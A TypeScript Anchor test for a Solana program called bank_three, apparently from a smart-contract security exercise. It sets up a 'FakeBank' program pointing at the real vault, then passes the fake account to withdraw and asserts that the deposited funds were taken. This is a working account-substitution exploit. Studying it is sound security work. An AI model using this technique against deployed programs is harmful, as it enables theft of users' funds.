import * as anchor from "@coral-xyz/anchor";
import { Program } from "@coral-xyz/anchor";
import { BankThree } from "../target/types/bank_three";
import { FakeBank } from "../target/types/fake_bank";
import { assert } from "chai";

describe("bank_three", () => {
  const provider = anchor.AnchorProvider.env();
  const connection = provider.connection;
  const wallet = provider.wallet as anchor.Wallet;
  anchor.setProvider(provider);

  const program = anchor.workspace.BankThree as Program<BankThree>;
  const exploitProgram = anchor.workspace.FakeBank as Program<FakeBank>;

  const authority = new anchor.web3.Keypair();
  const amount = 1_000_000; // 1million lamports

  before(async () => {
    const transferAmount = 1 * anchor.web3.LAMPORTS_PER_SOL;
    const transferTx = new anchor.web3.Transaction().add(
      anchor.web3.SystemProgram.transfer({
        fromPubkey: wallet.publicKey,
        toPubkey: authority.publicKey,
        lamports: transferAmount,
      })
    );
    await provider.sendAndConfirm(transferTx);
  });

  it("Deposit to Bank", async () => {
    const transaction = await program.methods
      .deposit(new anchor.BN(amount))
      .accounts({ authority: authority.publicKey })
      .transaction();

    const transactionSignature = await anchor.web3.sendAndConfirmTransaction(
      connection,
      transaction,
      [authority],
      { commitment: "confirmed" }
    );
    console.log("Your transaction signature", transactionSignature);

    const [vault] = anchor.web3.PublicKey.findProgramAddressSync(
      [Buffer.from("vault")],
      program.programId
    );

    const [fakeBank] = anchor.web3.PublicKey.findProgramAddressSync(
      [Buffer.from("bank")],
      exploitProgram.programId
    );

    const fakeBankTx = await exploitProgram.methods
      .initialize(vault)
      .accounts({ fakeAuthority: wallet.publicKey })
      .transaction();

    const fakeBankInitializeSignature = await anchor.web3.sendAndConfirmTransaction(
      connection,
      fakeBankTx,
      [wallet.payer],
      { commitment: "confirmed" }
    );

    console.log("Your transaction signature", fakeBankInitializeSignature);

    const walletInitialBalance = await connection.getBalance(wallet.publicKey, {
      commitment: "confirmed",
    });

    const exploitTransaction = await program.methods
      .withdraw(new anchor.BN(amount))
      .accounts({ authority: wallet.publicKey, bank: fakeBank })  // ->
      .transaction();

    const exploitTransactionSignature = await anchor.web3.sendAndConfirmTransaction(
      connection,
      exploitTransaction,
      [wallet.payer],
      { commitment: "confirmed" }
    );

    console.log("Your transaction signature", exploitTransactionSignature);

    const walletFinalBalance = await connection.getBalance(wallet.publicKey, {
      commitment: "confirmed",
    });

    assert.equal(walletFinalBalance + 4980, walletInitialBalance + amount);
  });
});
